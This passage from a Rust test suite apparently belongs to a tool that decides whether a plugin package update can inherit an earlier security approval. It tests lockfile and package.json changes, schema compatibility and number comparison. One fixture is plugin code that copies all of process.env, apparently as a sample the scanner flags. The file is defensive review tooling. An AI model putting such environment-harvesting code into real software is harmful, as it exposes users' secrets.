        ("a line break", format!("{}\n", package("1.0.0"))),
        ("indented", serde_json::to_string_pretty(&serde_json::from_str::<Value>(&package("1.0.0")).unwrap()).unwrap()),
    ] {
        let new = report(
            "1.0.1",
            &[("plugin.mjs", ENTRY), ("package.json", &text), ("package-lock.json", &lockfile("1.0.0", "1.0.0"))],
        );
        if cmp(&approved, &new).eligible {
            failures.push(format!("package.json {label}, same version"));
        }
    }
    // The lockfile with white space only, or with one of its two versions following and the other not.
    let spaced = format!("{} ", lockfile("1.0.0", "1.0.0"));
    let new =
        report("1.0.1", &[("plugin.mjs", ENTRY), ("package.json", &package("1.0.0")), ("package-lock.json", &spaced)]);
    if cmp(&approved, &new).eligible {
        failures.push("lockfile white space".to_owned());
    }
    for (label, lock) in [("top only", lockfile("1.0.1", "1.0.0")), ("root only", lockfile("1.0.0", "1.0.1"))] {
        let new = report(
            "1.0.1",
            &[("plugin.mjs", ENTRY), ("package.json", &package("1.0.1")), ("package-lock.json", &lock)],
        );
        if cmp(&approved, &new).eligible {
            failures.push(format!("lockfile {label}"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn a_record_of_schema_1_with_new_fields_or_without_optional_ones_still_reads() {
    let approved = report("1.0.0", &[("plugin.mjs", "export const all = { ...process.env };\n")]);
    let new = report("1.0.1", &[("plugin.mjs", "export const all = { ...process.env };\nexport const b = 1;\n")]);
    let answer = cmp(&approved, &new);
    assert!(!answer.findings_inherited.is_empty() && answer.version.is_some() && !answer.reasons.is_empty());
    // A later version adds fields at every level of the record.
    let mut richer = serde_json::to_value(&answer).unwrap();
    richer["a_field_of_the_future"] = json!({"x": 1});
    richer["version"]["released"] = json!("2027-01-01");
    richer["findings_inherited"][0]["risk"] = json!("low");
    richer["findings_inherited"][0]["findings"][0]["confidence"] = json!(0.9);
    if let Some(added) = richer["added"].as_array_mut().and_then(|added| added.first_mut()) {
        added["why"] = json!("because");
    }
    let read: Comparison = serde_json::from_value(richer).unwrap();
    assert_eq!(read, answer);
    // An older record leaves fields out: they are their default, and `eligible` is false.
    let mut poorer = serde_json::to_value(&answer).unwrap();
    for key in [
        "findings_inherited",
        "findings_new",
        "added",
        "version",
        "version_only",
        "removed",
        "new_files",
        "reasons",
        "schema",
        "eligible",
    ] {
        poorer.as_object_mut().unwrap().remove(key);
    }
    let read: Comparison = serde_json::from_value(poorer).unwrap();
    assert_eq!(read.changed, answer.changed);
    assert_eq!(read.inherited, answer.inherited);
    assert!(!read.eligible && read.reasons.is_empty() && read.version.is_none() && read.schema == 0);
    // The children leave their optional fields out too.
    let child: Comparison = serde_json::from_value(json!({"schema": 1, "version": {"to": "1.0.1"}, "findings_new": [{"findings": []}], "added": [{"group": "domain"}]})).unwrap();
    assert_eq!(child.version.unwrap().from, None);
    assert_eq!(child.findings_new[0].path, None);
    assert_eq!(child.added[0].item, "");
    // An empty record reads, and is not eligible.
    let empty: Comparison = serde_json::from_str("{}").unwrap();
    assert!(!empty.eligible);
}

#[test]
fn numbers_are_compared_as_written_and_everything_else_as_parsed() {
    let with = |version: &str, config: &str| {
        let package = format!(r#"{{"name":"acme","version":"{version}","config":{config}}}"#);
        report(version, &[("plugin.mjs", ENTRY), ("package.json", &package)])
    };
    let approved = with("1.0.0", r#"{"limit":3.0000000000000003e+30,"n":[1,2]}"#);
    let mut failures = Vec::new();
    // The same number written another way is another number to the code that reads the file.
    for (label, config) in [
        ("rounded to the same f64", r#"{"limit":3e30,"n":[1,2]}"#),
        ("the same value, an exponent", r#"{"limit":3.0000000000000003e30,"n":[1,2]}"#),
        ("a trailing zero", r#"{"limit":3.0000000000000003e+30,"n":[1,2.0]}"#),
        ("1 and 1e0", r#"{"limit":3.0000000000000003e+30,"n":[1e0,2]}"#),
        ("a number above 64 bits", r#"{"limit":3.0000000000000003e+30,"n":[1,18446744073709551617]}"#),
    ] {
        if cmp(&approved, &with("1.0.1", config)).eligible {
            failures.push(label);
        }
    }
    assert!(failures.is_empty(), "{failures:?}");
    // The same numbers with other white space and another escape for a letter: the same field.
    let spaced = with("1.0.1", "{ \"limit\" : 3.0000000000000003e+30 ,\n \"n\" : [ 1 , 2 ] }");
    let answer = cmp(&approved, &spaced);
    assert!(answer.eligible, "{:?}", answer.reasons);
    // A string that looks like a number is a string.
    let text_a = with("1.0.0", r#"{"label":"3e30 and 1.0"}"#);
    let text_b = with("1.0.1", r#"{"label":"3e30 and 1.0"}"#);
    assert!(cmp(&text_a, &text_b).eligible);
}
